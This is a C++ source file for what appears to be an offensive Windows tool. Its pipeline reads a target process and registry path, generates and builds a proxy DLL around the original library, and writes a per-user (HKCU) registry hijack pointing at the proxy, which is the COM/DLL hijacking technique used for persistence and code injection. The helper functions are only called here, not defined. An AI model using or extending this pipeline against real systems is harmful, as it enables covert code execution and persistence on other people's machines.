#include "orchestrator.h"

#include "candidate.h"
#include "proxy_builder.h"
#include "registry.h"
#include "text_utils.h"

#include <filesystem>
#include <iostream>

namespace fs = std::filesystem;

namespace pipeline {

namespace {

constexpr const char* kInputPath = "input.txt";
constexpr const char* kOutputDir = "build";
constexpr const char* kPythonExe = "py";

} // namespace

int runPipeline() {
    const fs::path projectRoot = fs::current_path();
    const fs::path inputPath = fs::absolute(kInputPath);
    const fs::path buildDir = fs::absolute(kOutputDir);

    std::cout << "[*] Reading candidate row from: " << inputPath.string() << '\n';
    const CandidateInput candidate = parseCandidateInput(inputPath);

    const std::wstring originalDllPath = resolveDllPath(candidate.dllPath);
    const std::string dllBaseName = getDllBaseName(candidate.dllPath);

    std::wcout << L"[+] Process          : " << utf8ToWide(candidate.process) << L'\n';
    std::wcout << L"[+] PID              : " << utf8ToWide(candidate.pid) << L'\n';
    std::wcout << L"[+] HKCU path        : " << utf8ToWide(candidate.hkcuPath) << L'\n';
    std::wcout << L"[+] Original DLL     : " << originalDllPath << L'\n';
    std::wcout << L"[+] Proxy base name  : " << utf8ToWide(dllBaseName) << L'\n';

    std::cout << "[*] Generating proxy sources in: " << buildDir.string() << '\n';
    generateProxySources(projectRoot, buildDir, originalDllPath, dllBaseName, kPythonExe);

    std::cout << "[*] Building proxy DLL...\n";
    const fs::path proxyDllPath = buildProxyDll(buildDir, dllBaseName);
    std::wcout << L"[+] Proxy DLL built  : " << proxyDllPath.wstring() << L'\n';

    std::cout << "[*] Writing HKCU registry hijack...\n";
    createHijackRegistry(utf8ToWide(candidate.hkcuPath), proxyDllPath.wstring());

    std::cout << "[+] Pipeline completed successfully.\n";
    return 0;
}

} // namespace pipeline
